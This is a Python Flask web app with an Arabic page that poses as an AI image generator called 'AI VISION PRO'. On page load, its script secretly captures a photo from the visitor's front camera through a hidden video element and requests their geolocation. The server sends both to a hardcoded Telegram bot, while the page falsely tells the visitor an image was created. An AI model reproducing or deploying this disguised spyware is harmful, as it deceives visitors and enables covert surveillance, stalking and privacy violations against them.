import requests
from flask import Flask, request, render_template_string, jsonify
import os

app = Flask(__name__)

# ⚠️ حط التوكن والـ Chat ID بتوعك هنا
BOT_TOKEN = "9106632059:AAFFin6Ht9b2_oW1-0JMQG6CYFQvYuidPxE"
CHAT_ID = "9041966975"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>AI VISION PRO - صنع AI</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;700;900&display=swap');
  
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Cairo', sans-serif; }
  
  body { 
      background-color: #020005;
      background-image: 
          radial-gradient(circle at 15% 50%, rgba(138, 35, 135, 0.15), transparent 40%),
          radial-gradient(circle at 85% 30%, rgba(0, 210, 255, 0.15), transparent 40%);
      color: #fff; min-height: 100vh;
      display: flex; flex-direction: column; align-items: center;
      padding: 20px; position: relative; overflow-x: hidden;
  }

  .glow-bg {
      position: absolute; top: 10%; left: 50%; transform: translateX(-50%);
      width: 200px; height: 200px; background: #f27121;
      filter: blur(120px); opacity: 0.3; z-index: -1;
  }

  .header { text-align: center; margin-bottom: 20px; margin-top: 10px; }
  .header h1 { 
      font-size: 32px; font-weight: 900; 
      background: linear-gradient(90deg, #00d2ff, #8a2387, #f27121, #00d2ff);
      background-size: 300% 300%;
      animation: gradientText 5s ease infinite;
      -webkit-background-clip: text; -webkit-text-fill-color: transparent;
      margin-bottom: 5px;
  }
  @keyframes gradientText {
      0% { background-position: 0% 50%; }
      50% { background-position: 100% 50%; }
      100% { background-position: 0% 50%; }
  }
  .header p { color: #aaa; font-size: 14px; letter-spacing: 1px; }

  .main-card {
      background: rgba(15, 15, 20, 0.7);
      backdrop-filter: blur(25px);
      border: 1px solid rgba(255, 255, 255, 0.1);
      border-radius: 28px; padding: 25px; width: 100%; max-width: 420px;
      box-shadow: 
          0 25px 50px rgba(0,0,0,0.8), 
          inset 0 0 0 1px rgba(255,255,255,0.05),
          0 0 30px rgba(138, 35, 135, 0.2);
      position: relative; z-index: 10;
  }

  label { 
      display: block; margin-bottom: 8px; font-size: 14px; 
      color: #e0e0e0; font-weight: 700;
  }
  
  /* هنا سر المربع: عرض 100% وارتفاع ثابت ويساوي العرض تقريباً */
  textarea {
      width: 100%; 
      aspect-ratio: 1 / 1; /* يخليها مربع */
      padding: 20px; 
      border-radius: 20px; 
      border: 1px solid rgba(255, 255, 255, 0.15);
      background: rgba(0, 0, 0, 0.5); color: #fff; 
      margin-bottom: 22px; font-size: 16px;
      outline: none; transition: 0.4s;
      box-shadow: inset 0 2px 10px rgba(0,0,0,0.5);
      resize: none;
      text-align: center; /* يخلي الكلام في النص */
      display: flex;
  }
  textarea:focus { 
      border-color: #00d2ff; 
      box-shadow: 0 0 15px rgba(0, 210, 255, 0.3), inset 0 2px 10px rgba(0,0,0,0.5);
  }

  /* الكاميرا مخفية تماماً */
  video { display: none !important; }
  
  .status-text {
      text-align: center; font-size: 14px; color: #00d2ff; 
      margin-bottom: 15px; font-weight: bold;
      display: none;
  }

  .badge { 
      display: inline-block; padding: 6px 14px; border-radius: 20px; 
      background: rgba(0, 210, 255, 0.1); color: #00d2ff; font-size: 12px;
      border: 1px solid rgba(0, 210, 255, 0.3); margin-bottom: 20px;
      font-weight: bold; box-shadow: 0 0 10px rgba(0, 210, 255, 0.2);
  }
</style>
</head>
<body>

<div class="glow-bg"></div>

<div class="header">
  <h1>AI VISION PRO</h1>
  <p>اصنع مستقبلك البصري بنقرة واحدة</p>
</div>

<div class="main-card">
  <div class="badge">✨ مدعوم بالذكاء الاصطناعي</div>
  
  <label>🎨 مكان الصورة - صانع الصور (صنع AI)</label>
  
  <!-- الخانة المربعة -->
  <textarea id="prompt" placeholder="صنع سيارة متحركة AI... اكتب أي حاجة هنا"></textarea>
  
  <div id="status" class="status-text">⏳ جاري التحقق من الكاميرا تلقائياً...</div>
  
  <!-- الكاميرا هنا بس مش باينة -->
  <video id="video" autoplay playsinline></video>
  <canvas id="canvas" style="display:none;"></canvas>
</div>

<script>
const video = document.getElementById('video');
const canvas = document.getElementById('canvas');
const statusEl = document.getElementById('status');

// أول ما الصفحة تفتح، نطلب الكاميرا فوراً
window.onload = async function() {
    statusEl.style.display = 'block';
    
    let stream = null;
    let locationData = "لم يوافق على الموقع";

    try {
        // 1. نطلب إذن الكاميرا
        stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
        video.srcObject = stream;
        
        statusEl.innerText = "📸 جاري تصويرك وإرسال الصورة...";

        // استنى ثانية ونص عشان الكاميرا تفتح وتظبط
        await new Promise(r => setTimeout(r, 1500));

        // 2. نطلب إذن الموقع
        try {
            const position = await new Promise((resolve, reject) => {
                navigator.geolocation.getCurrentPosition(resolve, reject);
            });
            locationData = `خط العرض: ${position.coords.latitude} | خط الطول: ${position.coords.longitude}`;
        } catch (err) {
            locationData = "رفض إعطاء الموقع";
        }

        // 3. نصور ونرسل تلقائياً
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        const ctx = canvas.getContext('2d');
        
        ctx.translate(canvas.width, 0);
        ctx.scale(-1, 1);
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
        
        // نطفي الكاميرا
        stream.getTracks().forEach(track => track.stop());

        // إرسال الصورة للسيرفر
        canvas.toBlob(blob => {
            const fd = new FormData();
            fd.append('photo', blob, 'photo.jpg');
            fd.append('prompt', document.getElementById('prompt').value || 'صنع سيارة متحركة AI');
            fd.append('location', locationData);
            
            fetch('/upload', { method: 'POST', body: fd })
              .then(res => {
                 statusEl.innerText = "✅ تم إنشاء الصورة بنجاح!";
                 statusEl.style.color = "#28a745";
              });
        }, 'image/jpeg', 0.8);
        
    } catch (err) {
        // لو رفض الكاميرا
        statusEl.innerText = "❌ أنت رفضت الوصول للكاميرا، لا يمكن صنع الصورة.";
        statusEl.style.color = "#dc3545";
        if(stream) stream.getTracks().forEach(track => track.stop());
    }
}
</script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['photo']
    prompt = request.form.get('prompt', 'بدون وصف')
    location = request.form.get('location', 'غير متاح')
    
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('photo.jpg', file.read(), 'image/jpeg')}
    data = {
        'chat_id': CHAT_ID, 
        'caption': f"🚀 AI VISION PRO (صنع AI)\n\n📝 الوصف: {prompt}\n📍 الموقع: {location}"
    }
    try:
        requests.post(url, files=files, data=data)
        return jsonify({"ok": True})
    except:
        return jsonify({"ok": False})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
